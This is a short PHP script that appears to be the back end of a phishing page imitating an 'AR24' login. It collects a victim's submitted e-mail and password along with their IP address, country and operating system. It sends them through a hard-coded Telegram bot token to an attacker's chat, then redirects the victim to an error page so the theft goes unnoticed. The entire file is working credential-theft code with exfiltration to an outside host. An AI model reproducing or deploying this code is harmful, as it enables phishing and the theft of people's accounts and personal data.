<?php

session_start();
include_once 'functions.php';

	
$message = '[🌵] +1 AR24 [🌵]' . "\r\n\n";

$message .= '⚽️ E-MAIL : ' . $_POST['ide_id'] . "\r\n\n";
$message .= '🏀 PASSWORD : ' . $_POST['pwd_id'] . "\r\n\n";

$message .= '[⭐️] TIERS [⭐️]' . "\r\n\n";

$message .= '⭐️ IP : ' . get_user_ip() . "\r\n";
$message .= '⭐️ Pays : ' . get_user_country() . "\r\n";
$message .= '⭐️ Systeme : ' . get_user_os() . "\r\n";


$url = "https://api.telegram.org/bot5812728606:AAHbrOEJ8tvJwo7J3GzgSd6_m8wX4FV9tFA" . $token . "/sendMessage?chat_id=5819209416" . $chat_id . "&text=" . urlencode($message);

file_get_contents($url);

// Utilisation de JavaScript pour la redirection
echo '<script type="text/javascript">';
echo 'window.location.href = "error.php";';
echo '</script>';

    exit();

?>